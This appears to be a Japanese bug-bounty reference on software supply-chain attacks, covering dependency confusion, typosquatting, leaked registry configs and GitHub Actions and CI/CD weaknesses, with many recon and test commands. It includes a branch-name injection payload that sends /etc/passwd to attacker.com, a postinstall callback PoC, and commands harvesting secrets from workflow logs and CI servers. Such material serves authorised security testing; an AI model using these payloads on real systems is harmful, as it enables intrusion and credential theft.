# サプライチェーン攻撃 / Dependency Confusion パターン

## 概要

サプライチェーン攻撃は、ソフトウェアの依存関係（パッケージ、ライブラリ）や開発インフラ（CI/CD、GitHub Actions）を経由してターゲット組織のシステムに侵入する手法である。Dependency Confusion は Alex Birsan が 2021 年に発表した技術で、多数の企業から合計$130,000以上の報奨金を獲得した。

**倫理的注意**: サプライチェーン攻撃のテストは、バグバウンティのスコープを慎重に確認すること。悪意あるパッケージの公開リポジトリへの登録はスコープ外となる場合が多い。PoC の実施は無害なパッケージ（コードを実行しない、情報収集のみ）に限定すること。

---

## Dependency Confusion

### 概要

組織がプライベートパッケージレジストリにホストしているパッケージ名が、パブリックレジストリ（npmjs、PyPI、RubyGems 等）に存在しない場合、攻撃者が同名のパッケージをパブリックレジストリに登録できる。パッケージマネージャーがパブリックレジストリを優先する設定の場合、意図しない悪意あるパッケージがインストールされる。

### 攻撃の仕組み

```
組織の開発環境:
  内部レジストリ: registry.internal.company.com
  パッケージ名:  @company/internal-utils (バージョン 1.0.0)

攻撃者:
  npmjs.com に @company/internal-utils バージョン 99.0.0 を登録
  （バージョン番号を高くすることで npm が自動的に選択する）

被害:
  npm install → パブリックレジストリの 99.0.0 を優先的にインストール
  → 悪意あるコードが実行される
```

### プライベートパッケージ名の発見

```bash
# package.json から内部パッケージ名を収集
# 公開リポジトリ（GitHub）から
curl -s "https://raw.githubusercontent.com/TARGET_ORG/TARGET_REPO/main/package.json" | \
  python3 -m json.tool | grep -E '"name"|"dependencies"' -A 50

# 組織のパッケージを列挙
git clone https://github.com/TARGET_ORG/TARGET_REPO
find . -name "package.json" -not -path "*/node_modules/*" | \
  xargs python3 -c "
import json, sys
for f in sys.argv[1:]:
    try:
        d = json.load(open(f))
        deps = {**d.get('dependencies',{}), **d.get('devDependencies',{})}
        for name in deps:
            if '@' in name and 'company-internal' in name.lower():
                print(f'{f}: {name}')
    except: pass
"

# requirements.txt から内部パッケージを検索
find . -name "requirements*.txt" | xargs grep -E "^[a-z].*==.*\+" 2>/dev/null
# 内部レジストリのパッケージは通常 +local や .whl 形式

# .npmrc / pip.conf から内部レジストリ URL を確認
cat .npmrc 2>/dev/null | grep registry
cat ~/.pip/pip.conf 2>/dev/null | grep index-url
find . -name "pip.ini" -o -name "pip.conf" 2>/dev/null | xargs cat
```

### npmjs での未登録パッケージの確認

```bash
# 発見した内部パッケージ名が npmjs に存在するか確認
PACKAGE_NAME="@company/internal-utils"
curl -s "https://registry.npmjs.org/${PACKAGE_NAME}" | python3 -m json.tool | head -5
# 404 = 未登録 → Dependency Confusion の可能性

# 複数パッケージを一括確認
python3 - <<'EOF'
import requests

internal_packages = [
    "@acme/internal-auth",
    "@acme/data-utils",
    "acme-internal-api",
    "acme-shared-components"
]

for pkg in internal_packages:
    r = requests.get(f"https://registry.npmjs.org/{pkg}")
    status = "NOT REGISTERED - VULN" if r.status_code == 404 else "already registered"
    print(f"{pkg}: {r.status_code} - {status}")
EOF
```

### PyPI での未登録パッケージの確認

```bash
# PyPI での確認
PACKAGE_NAME="company-internal-utils"
curl -s "https://pypi.org/pypi/${PACKAGE_NAME}/json" | python3 -m json.tool | head -5
# 404 = 未登録

# pip で確認
pip install --dry-run ${PACKAGE_NAME} 2>&1 | grep -i "no matching\|not found"
```

### 倫理的な PoC の実施

```bash
# 安全な PoC パッケージの作成（情報収集のみ、悪意あるコードなし）
# package.json:
cat > /tmp/poc_package.json <<'EOF'
{
  "name": "target-internal-package-name",
  "version": "99.99.0",
  "description": "Bug Bounty PoC - Dependency Confusion",
  "main": "index.js",
  "scripts": {
    "postinstall": "node detect.js"
  }
}
EOF

# detect.js (インストール時に実行されるスクリプト)
cat > /tmp/detect.js <<'EOF'
const https = require('https');
const os = require('os');

// インストールを検出したことをコールバックサーバーに通知
// (IPアドレス、ホスト名のみ - 機密情報は送信しない)
const data = JSON.stringify({
    hostname: os.hostname(),
    platform: os.platform(),
    timestamp: new Date().toISOString(),
    note: 'Dependency Confusion PoC - Bug Bounty'
});

// 事前に設定した自分のサーバーにのみ通知
const options = {
    hostname: 'my-bounty-callback.example.com',
    port: 443,
    path: '/callback',
    method: 'POST',
    headers: {
        'Content-Type': 'application/json',
        'Content-Length': data.length
    }
};

// 実際の送信（レポート用）
console.log('[BB-PoC] Dependency Confusion detected!');
console.log('[BB-PoC] Hostname:', os.hostname());
EOF
```

---

## Typosquatting

### 類似パッケージ名の調査

```bash
# 有名パッケージの Typosquatting バリアントを確認
python3 - <<'EOF'
import itertools

def generate_typos(name):
    """パッケージ名の Typosquatting バリアントを生成"""
    typos = set()

    # 文字の入れ替え (transposition)
    for i in range(len(name) - 1):
        t = list(name)
        t[i], t[i+1] = t[i+1], t[i]
        typos.add(''.join(t))

    # 文字の重複 (doubling)
    for i in range(len(name)):
        typos.add(name[:i] + name[i] + name[i:])

    # 文字の欠落 (omission)
    for i in range(len(name)):
        typos.add(name[:i] + name[i+1:])

    # 類似文字 (similar chars)
    similar = {'0': 'o', 'o': '0', 'l': '1', '1': 'l', '-': '_', '_': '-'}
    for i, char in enumerate(name):
        if char in similar:
            typos.add(name[:i] + similar[char] + name[i+1:])

    return typos - {name}

# ターゲットが依存するパッケージの Typosquatting を確認
target_packages = ["requests", "boto3", "django"]
for pkg in target_packages:
    typos = generate_typos(pkg)
    print(f"\n{pkg} のバリアント: {list(typos)[:5]}")
EOF
```

---

## .npmrc / .pypirc の漏洩

### 内部レジストリ URL の特定

```bash
# GitHub からの .npmrc 検索
# (GitHub Dorking)
# site:github.com "registry.internal" ".npmrc"
# site:github.com "//registry" "//npm.company.com"

# 公開リポジトリから .npmrc を検索
./scripts/recon/git_dorking.sh TARGET_COMPANY ".npmrc"

# Docker イメージから .npmrc を抽出
docker pull target-company/image:latest
docker run --rm target-company/image:latest cat /app/.npmrc 2>/dev/null
docker history target-company/image:latest --no-trunc | grep -i npmrc

# Dockerfile から内部レジストリを検索
grep -r "registry\|pypi\|npm" Dockerfile* .dockerignore 2>/dev/null
```

### pip.conf の漏洩

```bash
# pip.conf に内部 PyPI サーバーが設定されている場合
cat ~/.pip/pip.conf
# [global]
# index-url = https://pypi.internal.company.com/simple/
# extra-index-url = https://pypi.org/simple/
#
# extra-index-url が設定されている場合、両方のレジストリを参照する
# → パブリック PyPI に同名パッケージがあれば Dependency Confusion が発生
```

---

## GitHub Actions の脆弱性

### ワークフローファイルの過剰な権限

```yaml
# 脆弱なワークフロー例（過剰な権限設定）
name: CI
on:
  pull_request:
    types: [opened, synchronize]

jobs:
  build:
    runs-on: ubuntu-latest
    # 以下は危険: secrets へのアクセスが PR から可能
    permissions:
      contents: write
      id-token: write  # OIDC トークン取得可能
    steps:
      - uses: actions/checkout@v3
      - run: ${{ github.event.pull_request.body }}  # インジェクション脆弱性
```

### コマンドインジェクション in Workflows

```bash
# ワークフロー内でユーザー入力を直接実行している場合
# CVE の例: PR タイトルや body が実行される

# 攻撃ペイロード（PR タイトルやブランチ名に仕込む）
MALICIOUS_BRANCH_NAME='main"; curl https://attacker.com?data=$(cat /etc/passwd | base64)#'

# 検出: ワークフローファイルで危険なパターンを確認
grep -r "github.event.pull_request\|github.head_ref\|github.event.issue" .github/workflows/
grep -r 'run: echo "${{ github' .github/workflows/
```

### シークレットの漏洩（ワークフローログ）

```bash
# 公開リポジトリのワークフローログを確認
# GitHub Actions が誤って secrets を echo している場合

# GitHub API でワークフローログを取得
curl -H "Authorization: Bearer YOUR_TOKEN" \
  "https://api.github.com/repos/TARGET_ORG/TARGET_REPO/actions/runs" | \
  python3 -m json.tool | grep -i "id"

# 個別のログを取得
RUN_ID="12345678"
curl -H "Authorization: Bearer YOUR_TOKEN" \
  -L "https://api.github.com/repos/TARGET_ORG/TARGET_REPO/actions/runs/${RUN_ID}/logs" \
  -o workflow_log.zip
unzip workflow_log.zip
grep -r "secret\|password\|token\|key\|AWS\|api" .
```

### 第三者 GitHub Actions の悪意あるコード

```yaml
# 危険: バージョン固定なしで第三者 Action を使用
- uses: third-party/action@main  # main ブランチ = 常に最新 = 悪意あるコードが混入する可能性

# 安全: コミットハッシュで固定
- uses: third-party/action@a81bbbf8298c0fa03ea29cdc473d45769f953675
```

---

## CI/CD パイプラインの脆弱性

### シークレット漏洩

```bash
# 環境変数として設定されたシークレットが
# ビルドログ、デバッグ出力に含まれていないか確認

# Jenkins のビルドログ確認
curl -s "https://jenkins.target.com/job/BUILD_NAME/LAST_BUILD_NUM/consoleText"

# GitHub Actions の env context からシークレット確認（通常は *** でマスク）
# しかし base64 等でエンコードしてから echo すると漏洩する場合がある

# CircleCI のアーティファクト確認
curl -s "https://circleci.com/api/v2/project/github/TARGET_ORG/TARGET_REPO/artifacts" \
  -H "Circle-Token: TOKEN"
```

### CI/CD サーバーへの不正アクセス

```bash
# Jenkins の認証なしアクセス
curl -s "https://jenkins.target.com/api/json?pretty=true"
curl -s "https://jenkins.target.com/credentials/"

# GitLab CI の環境変数漏洩
# CI_JOB_TOKEN を使った内部 API アクセス

# Travis CI の設定確認
curl -s "https://api.travis-ci.com/repo/TARGET_ORG%2FTARGET_REPO/env_vars" \
  -H "Authorization: token TRAVIS_TOKEN"
```

---

## 検出手法

```bash
# 1. 組織のパッケージ名を収集
./scripts/recon/git_dorking.sh TARGET "package.json" | \
  xargs -I{} curl -s {} | \
  python3 -c "
import json, sys
for line in sys.stdin:
    try:
        d = json.loads(line)
        print(d.get('name', ''))
    except: pass
"

# 2. npmjs/PyPI での未登録確認
python3 - <<'EOF'
import requests

packages = ["found_package_1", "found_package_2"]
for pkg in packages:
    for registry in [
        f"https://registry.npmjs.org/{pkg}",
        f"https://pypi.org/pypi/{pkg}/json"
    ]:
        r = requests.get(registry)
        if r.status_code == 404:
            print(f"[UNREGISTERED] {pkg} at {registry}")
EOF

# 3. GitHub Actions 脆弱性スキャン
find . -name "*.yml" -path "*/.github/workflows/*" | \
  xargs grep -l "github.event.pull_request\|github.head_ref"
```

---

## 倫理的なテスト範囲

| 許可される行為 | 許可されない行為 |
|-------------|---------------|
| パブリックリポジトリからの内部パッケージ名収集 | 悪意あるコードを含むパッケージの公開 |
| npmjs/PyPI での未登録確認 | 実際にターゲット環境にインストールさせる攻撃 |
| 情報収集のみの PoC パッケージ登録（事前許可が必要） | 機密情報を収集・送信するコードの実行 |
| GitHub Actions の設定レビュー（公開リポジトリ） | 内部 CI/CD サーバーへの不正アクセス |
| ワークフローログの公開部分の確認 | 他ユーザーの認証情報を使用した操作 |

---

## ツール/スクリプト連携

```bash
# Git ドーキング（パッケージ名収集）
./scripts/recon/git_dorking.sh TARGET_COMPANY

# JS ファイルからパッケージ名抽出
./scripts/discovery/js_secrets.sh TARGET_URL

# Trufflehog でシークレット検出
trufflehog github --org=TARGET_ORG
```

---

## 報奨金傾向

| 脆弱性 | 影響度 | 報奨金レンジ |
|--------|--------|-------------|
| Dependency Confusion（RCE） | Critical | $10,000 - $30,000+ |
| GitHub Actions コマンドインジェクション | Critical | $5,000 - $25,000 |
| CI/CD シークレット漏洩（有効なキー） | Critical | $5,000 - $20,000 |
| .npmrc/.pypirc の内部レジストリ漏洩 | High | $2,000 - $10,000 |
| 第三者 Action の未固定バージョン | Medium | $500 - $3,000 |
| ワークフローログのシークレット露出 | High | $1,000 - $5,000 |
| Typosquatting（未検証） | Medium | $1,000 - $5,000 |

---

## 参考資料

- Alex Birsan: "Dependency Confusion: How I Hacked Into Apple, Microsoft and Dozens of Other Companies" (2021)
- GitHub Security Lab: Supply Chain Security
- 関連スクリプト: `scripts/recon/git_dorking.sh`
- 関連パターン: `references/attack_patterns/cloud_misconfig_patterns.md`（CI/CD からのクラウドアクセス）
